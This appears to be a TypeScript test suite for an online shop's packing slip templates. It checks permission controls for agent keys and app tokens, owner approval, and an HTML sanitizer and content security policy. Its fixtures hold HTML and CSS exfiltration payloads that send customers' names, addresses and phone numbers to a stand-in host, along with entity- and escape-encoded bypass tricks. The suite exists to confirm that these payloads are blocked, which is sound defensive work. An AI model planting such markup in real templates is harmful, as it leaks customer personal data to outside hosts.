// The packing slip template is a read surface. A key an agent holds must not be able to save markup that makes a slip, opened
// later by staff, send the customer's data to another host. Real app, real Postgres.
import assert from "node:assert/strict";
import { after, before, describe, test } from "node:test";
import { actionNeeds } from "../apps/scopes.ts";
import { createKey } from "../governance/keys.ts";
import { orderWorld } from "../orders/test-support.ts";
import type { OrderWorld } from "../orders/test-support.ts";
import { mockShop } from "../content/test-support.ts";
import type { MockShop } from "../content/test-support.ts";
import { mediaOriginsOf, mediaStorageFor } from "../storage/config.ts";
import { sanitizeSlipHtml } from "./slip-html.ts";
import { pageCsp } from "./packing-slip.ts";

const OUTSIDE = "collector.example.net";
// Everything a template can use to make a browser contact another host, with the customer's name, address and phone in the address.
const LEAKY_TEMPLATE = `<section class="slip">
<img src="https://${OUTSIDE}/pixel.png?n={{ order.shipping_address.name | url_encode }}&s={{ order.shipping_address.address1 | url_encode }}" alt="x">
<img srcset="https://${OUTSIDE}/a.png 1x, https://${OUTSIDE}/b.png 2x" src="data:text/html;base64,PHNjcmlwdD4=" alt="y">
<img src="//${OUTSIDE}/protocol-relative.png">
<img src="https://{{ order.shipping_address.name | slice: 0, 3 }}.${OUTSIDE}/by-host.png">
<link rel="stylesheet" href="https://${OUTSIDE}/x.css?p={{ order.phone | url_encode }}">
<link rel="prefetch" href="https://${OUTSIDE}/prefetch">
<meta http-equiv="refresh" content="0;url=https://${OUTSIDE}/refresh?n={{ order.shipping_address.name | url_encode }}">
<base href="https://${OUTSIDE}/">
<style>@import url("https://${OUTSIDE}/import.css"); .a { background: url(https://${OUTSIDE}/bg.png); } .b { background: image-set("https://${OUTSIDE}/set.png" 1x); } .c { background: u\\72l(https://${OUTSIDE}/esc.png); }</style>
<div style="background:url('https://${OUTSIDE}/inline.png');width:1px">inline</div>
<a href="https://${OUTSIDE}/click?n={{ order.shipping_address.name | url_encode }}">click</a>
<a href="javascript:alert(1)">js</a>
<video poster="https://${OUTSIDE}/poster.png" src="https://${OUTSIDE}/v.mp4"></video>
<svg><image href="https://${OUTSIDE}/svg.png"/></svg>
<iframe src="https://${OUTSIDE}/frame"></iframe>
<form action="https://${OUTSIDE}/form"><input type="image" src="https://${OUTSIDE}/input.png"></form>
<script src="https://${OUTSIDE}/s.js"></script>
<div onclick="fetch('https://${OUTSIDE}')" data-x="https://${OUTSIDE}">kept text</div>
<p>{{ order.shipping_address.name }}</p>
</section>`;

describe("the packing slip template is a person's, and the slip cannot reach another host", () => {
  let w: OrderWorld;
  let staff: string;
  let agent: string;
  let piiAgent: string;
  before(async () => {
    w = await orderWorld("mq7b6slip");
    const st = await createKey(w.db, { orgId: w.shop.orgId, kind: "person", role: "staff", display: "Sam" });
    const ag = await createKey(w.db, { orgId: w.shop.orgId, kind: "agent", display: "Bot", onBehalfOf: st.id });
    const pii = await createKey(w.db, { orgId: w.shop.orgId, kind: "agent", display: "PII bot", onBehalfOf: st.id });
    await w.t.pool.query("update base.cm__gov_keys set scopes = array['customer_pii'] where org_id = $1 and id = $2", [w.shop.orgId, pii.id]);
    [staff, agent, piiAgent] = [st.key, ag.key, pii.key];
  });
  after(async () => { await w.done(); });

  const as = async (key: string, method: string, path: string, body?: unknown) => {
    const res = await w.app.request(`/admin/v1/orgs/${w.shop.orgId}${path}`, { method, headers: { authorization: `Bearer ${key}`, "content-type": "application/json" }, body: body === undefined ? undefined : JSON.stringify(body) });
    const text = await res.text();
    return { status: res.status, text, csp: res.headers.get("content-security-policy") ?? "", referrer: res.headers.get("referrer-policy") ?? "", json: (() => { try { return JSON.parse(text); } catch { return undefined; } })() as any };
  };
  const templateRow = async () => (await w.t.pool.query("select body, version from base.cm__packing_slip_templates where org_id = $1", [w.shop.orgId])).rows[0] as { body: string; version: number } | undefined;

  test("an agent key cannot save or reset the template, with or without a scope: nothing is stored, nothing waits for approval", async () => {
    for (const key of [agent, piiAgent]) {
      const put = await as(key, "PUT", "/packing-slip-template", { body: LEAKY_TEMPLATE });
      assert.equal(put.status, 403, put.text);
      assert.equal(await templateRow(), undefined, "no template was stored");
      const del = await as(key, "DELETE", "/packing-slip-template");
      assert.equal(del.status, 403, del.text);
    }
    const pending = await w.t.pool.query("select 1 from base.cm__gov_requests where org_id = $1 and action like 'cm.packing_slip_template.%'", [w.shop.orgId]);
    assert.equal(pending.rowCount, 0, "a refused request leaves no request behind to approve");
  });

  test("the template is not an operator agent tool, and no app token may run it", async () => {
    const manifest = await as(staff, "GET", "/manifest/operator");
    assert.equal(manifest.status, 200, manifest.text);
    assert.ok(!manifest.json.writes.some((x: any) => String(x.action).startsWith("cm.packing_slip_template.")), "no tool for an agent");
    assert.equal(actionNeeds("cm.packing_slip_template.set"), null);
    assert.equal(actionNeeds("cm.packing_slip_template.reset"), null);
  });

  test("staff ask and an owner approves; the owner's own save is direct", async () => {
    const asked = await as(staff, "PUT", "/packing-slip-template", { body: "<p>{{ shop.name }}</p>" });
    assert.equal(asked.status, 202, asked.text);
    assert.equal(await templateRow(), undefined, "waits for the owner");
    const approved = await w.admin("POST", `/approvals/${asked.json.requestId}/approve`, { note: "ok" });
    assert.equal(approved.status, 200, JSON.stringify(approved.json));
    assert.equal((await templateRow())?.version, 1);
    const direct = await w.admin("PUT", "/packing-slip-template", { body: "<p>{{ shop.name }} again</p>", expectedVersion: 1 });
    assert.equal(direct.status, 200, JSON.stringify(direct.json));
  });

  test("a person's template with outside addresses prints no outside address, and the page may load nothing from outside", async () => {
    const saved = await w.admin("PUT", "/packing-slip-template", { body: LEAKY_TEMPLATE });
    assert.equal(saved.status, 200, JSON.stringify(saved.json));
    const order = await w.place([{ variant: w.shop.B, quantity: 1 }]);
    for (const path of [`/orders/${order.number}/packing-slip.html`, `/packing-slips/print?orders=${order.number}`]) {
      const res = await as(staff, "GET", path);
      assert.equal(res.status, 200, path);
      assert.ok(!res.text.includes(OUTSIDE), `${path}: the host is nowhere in the page`);
      const body = res.text.slice(res.text.indexOf("<body>"));
      assert.doesNotMatch(body, /<(link|meta|base|script|iframe|form|input|video|svg)\b/i, `${path}: no tag that loads or navigates`);
      assert.doesNotMatch(body, /\bsrcset\b|\bonclick\b|javascript:|@import|image-set/i, path);
      assert.match(res.text, /kept text/, "the text of a removed element or attribute stays");
      assert.match(res.text, /Ada Lovelace/, "the slip still shows the shipping name");
      assert.match(res.csp, /default-src 'none'/);
      assert.match(res.csp, /img-src 'self' data:(;|$)/, "images: the shop's own files and inline ones only");
      assert.doesNotMatch(res.csp, /https?:|\*|script-src|unsafe-eval/);
      assert.match(res.csp, /object-src 'none'/);
      assert.match(res.csp, /form-action 'none'/);
      assert.match(res.csp, /base-uri 'none'/);
      assert.equal(res.referrer, "no-referrer");
    }
  });

  test("the shop's own images stay: an uploaded file's path and a data image", async () => {
    const mediaPath = `/media/${w.shop.orgId}/0197a000-0000-7000-8000-000000000001.png`;
    const dataImage = "data:image/png;base64,iVBORw0KGgo=";
    await w.admin("PUT", "/packing-slip-template", { body: `<img class="own" src="${mediaPath}" alt="own"><img class="inline" src="${dataImage}" alt="inline">` });
    const order = await w.place([{ variant: w.shop.B, quantity: 1 }]);
    const res = await as(staff, "GET", `/orders/${order.number}/packing-slip.html`);
    assert.ok(res.text.includes(`src="${mediaPath}"`), res.text);
    assert.ok(res.text.includes(`src="${dataImage}"`));
  });

  test("the built-in template falls back to the shop name when the shop's logo is on another host", async () => {
    await w.ok("DELETE", "/packing-slip-template", undefined);
    await w.t.pool.query("update base.cm__shops set brand_logo_url = $2 where org_id = $1", [w.shop.orgId, `https://${OUTSIDE}/logo.png`]);
    const order = await w.place([{ variant: w.shop.B, quantity: 1 }]);
    const res = await as(staff, "GET", `/orders/${order.number}/packing-slip.html`);
    assert.ok(!res.text.includes(OUTSIDE));
    assert.doesNotMatch(res.text, /<img\b/);
    assert.match(res.text, /<h1>/);
  });
});

describe("an app token and the packing slip template", () => {
  let s: MockShop;
  before(async () => { s = await mockShop("mq7b6apptok", { events: { key: "test-webhook-key-not-a-secret", allowInsecure: false, inline: false } }); });
  after(async () => { await s.dropAll(); });

  test("an app token, however many scopes the app holds, cannot save or reset the template, in either header; nothing is stored or queued", async () => {
    const app = await s.ok("POST", "/apps", { title: "Slip app", kind: "custom", scopes: ["read_orders", "write_orders", "read_customers", "write_customers", "read_fulfillments", "write_fulfillments", "read_content", "write_content"] }, 201);
    const token = (await s.ok("POST", `/apps/${app.app.id}/install`, {})).accessToken as string;
    assert.match(token, /^cmat_/);
    for (const headers of [{ authorization: `Bearer ${token}` }, { "x-shopify-access-token": token }] as Record<string, string>[]) {
      for (const [method, body] of [["PUT", { body: LEAKY_TEMPLATE }], ["DELETE", undefined]] as const) {
        const res = await s.app.request(`/admin/v1/orgs/${s.orgId}/packing-slip-template`, { method, headers: { ...headers, "content-type": "application/json" }, body: body === undefined ? undefined : JSON.stringify(body) });
        assert.ok(res.status === 401 || res.status === 403, `${method} ${Object.keys(headers)[0]}: ${res.status} ${await res.text()}`);
      }
    }
    assert.equal((await s.pool.query("select 1 from base.cm__packing_slip_templates where org_id = $1", [s.orgId])).rowCount, 0, "no template was stored");
    assert.equal((await s.pool.query("select 1 from base.cm__gov_requests where org_id = $1 and action like 'cm.packing_slip_template.%'", [s.orgId])).rowCount, 0);
  });
});

describe("sanitizeSlipHtml", () => {
  const policy = { orgId: "11111111-2222-4333-8444-555555555555", origins: ["https://blob.example.com"] };
  const file = "0197a000-0000-7000-8000-000000000001.png";

  test("keeps the markup a slip needs", () => {
    const html = `<section class="slip"><header><h1>Shop</h1></header><table><thead><tr><th>Item</th></tr></thead><tbody><tr><td class="qty" colspan="2">2</td></tr></tbody></table><p>a<br>b &amp; c</p></section>`;
    assert.equal(sanitizeSlipHtml(html, policy), html);
  });
  test("an image from the configured storage origin stays; from another origin, another path or another org goes", () => {
    assert.equal(sanitizeSlipHtml(`<img src="https://blob.example.com/${policy.orgId}/${file}" alt="a">`, policy), `<img src="https://blob.example.com/${policy.orgId}/${file}" alt="a">`);
    for (const src of [`https://blob.example.com.evil.example/${policy.orgId}/${file}`, `https://blob.example.com/${policy.orgId}/${file}?x=1`, `https://blob.example.com/other/${file}`,
      `https://blob.example.com/99999999-2222-4333-8444-555555555555/${file}`, `https://user@blob.example.com/${policy.orgId}/${file}`, `http://blob.example.com/${policy.orgId}/${file}`,
      "data:image/svg+xml;base64,PHN2Zz4=", "data:text/html,<b>", "javascript:alert(1)", "/\\evil.example/x.png", "//evil.example/x.png"]) {
      assert.equal(sanitizeSlipHtml(`<img src="${src}" alt="a">`, policy), "", src);
    }
  });
  test("an entity or case trick does not get an address past it", () => {
    for (const tag of [`<IMG SRC="&#104;ttps://evil.example/x.png">`, `<img src=https://evil.example/x.png>`, `<img/src="https://evil.example/x.png">`, `<img src='https://evil.example/x.png'`,
      `<img src="https://evil.example/x.png" src="${`/media/${policy.orgId}/${file}`}">`, `<a href="&#x6A;avascript:alert(1)">x</a>`, `<!-- <img src="https://evil.example/x.png"> -->`, `<textarea><img src="https://evil.example/x.png"></textarea>`, `<style>a{background:UrL( "https://evil.example/x" )}</style>`,
      `<style>a{background:url(https://evil.example/x}</style>`, `<div style="background:\\75rl(https://evil.example/x)">x</div>`, `<style>@IMPORT 'https://evil.example/x.css';</style>`]) {
      assert.ok(!sanitizeSlipHtml(tag, policy).includes("evil.example"), `${tag} -> ${sanitizeSlipHtml(tag, policy)}`);
    }
  });
  // What a browser sees is the output with its entities decoded and its CSS escapes decoded, so the check is run on that.
  const browserView = (html: string) => html.replace(/&#x([0-9a-f]+);?/gi, (_m, h: string) => String.fromCodePoint(parseInt(h, 16))).replace(/&#(\d+);?/g, (_m, d: string) => String.fromCodePoint(Number(d)))
    .replace(/&(lpar|rpar|colon|sol|period|quot|apos|amp|lt|gt);/gi, (_m, n: string) => ({ lpar: "(", rpar: ")", colon: ":", sol: "/", period: ".", quot: '"', apos: "'", amp: "&", lt: "<", gt: ">" } as Record<string, string>)[n.toLowerCase()]);
  test("an entity-encoded, double-escaped or repeated @import in a style does not get an address past the sanitizer", () => {
    for (const html of [
      `<div style="background:&#117;rl(https://evil.example/a.png)">x</div>`, `<div style="background:&#x75;rl&#40;https://evil.example/a.png&#41;">x</div>`,
      `<div style="background:url&lpar;https://evil.example/a.png&rpar;">x</div>`, `<div style="background:u\\72l(https://evil.example/a.png)">x</div>`,
      `<div style="background:\\5c 75rl(https://evil.example/a.png)">x</div>`, `<div style="background:&#92;75rl(https://evil.example/a.png)">x</div>`,
      `<style>@imp@import;ort url(https://evil.example/a.css);</style>`, `<style>@im@import 'x';port 'https://evil.example/a.css';</style>`,
      `<style>@\\69mport 'https://evil.example/a.css';</style>`, `<style>@@import;import 'https://evil.example/a.css';</style>`,
    ]) {
      const out = sanitizeSlipHtml(html, policy);
      assert.ok(!browserView(out).includes("evil.example"), `${html} -> ${out}`);
      assert.ok(!/@import/i.test(browserView(out)), `${html} -> ${out}`);
    }
  });
  test("a harmless style survives, with its ampersand written as an entity", () => {
    assert.equal(sanitizeSlipHtml(`<div style="width:10px">x</div>`, policy), `<div style="width:10px">x</div>`);
  });
  test("an anchor keeps its text and only an in-page link", () => {
    assert.equal(sanitizeSlipHtml(`<a href="#top">t</a><a href="https://evil.example/">e</a>`, policy), `<a href="#top">t</a><a>e</a>`);
  });
  test("text with a stray angle bracket cannot start a tag", () => {
    const out = sanitizeSlipHtml(`1 < 2 and <3`, policy);
    assert.ok(!out.includes("<"), out);
  });
});

describe("a template with a NUL character", () => {
  test("is refused with 422, not a 500", async () => {
    const w = await orderWorld("mq7b7nul");
    try {
      for (const body of ["<p>a\u0000b</p>", "<p>{{ shop.name }}\u0000</p>"]) {
        const res = await w.admin("PUT", "/packing-slip-template", { body });
        assert.equal(res.status, 422, JSON.stringify(res.json));
      }
      assert.equal((await w.t.pool.query("select 1 from base.cm__packing_slip_templates where org_id = $1", [w.shop.orgId])).rowCount, 0);
    } finally { await w.done(); }
  });
});

describe("where a slip may load the shop's images from", () => {
  test("the origins come from the storage the deployment has, and from ARCHWAY_MEDIA_ORIGINS; a path, a login or another scheme is left out", () => {
    assert.deepEqual(mediaOriginsOf(mediaStorageFor({}, {})), []);
    assert.deepEqual(mediaOriginsOf(mediaStorageFor({}, { BLOB_READ_WRITE_TOKEN: "vercel_blob_rw_AbC123_secretsecret" })), ["https://abc123.public.blob.vercel-storage.com"]);
    assert.deepEqual(mediaOriginsOf(mediaStorageFor({}, { ARCHWAY_MEDIA_ORIGINS: "https://cdn.example.com/, https://cdn.example.com/x, ftp://a.example, https://u:p@b.example, *" })), ["https://cdn.example.com"]);
  });
  test("the page's policy names exactly those origins for images and nothing else", () => {
    assert.match(pageCsp([]), /img-src 'self' data:;/);
    assert.match(pageCsp(["https://cdn.example.com"]), /img-src 'self' data: https:\/\/cdn\.example\.com;/);
    assert.doesNotMatch(pageCsp(["https://cdn.example.com"]), /script-src|unsafe-eval|\*/);
  });
});
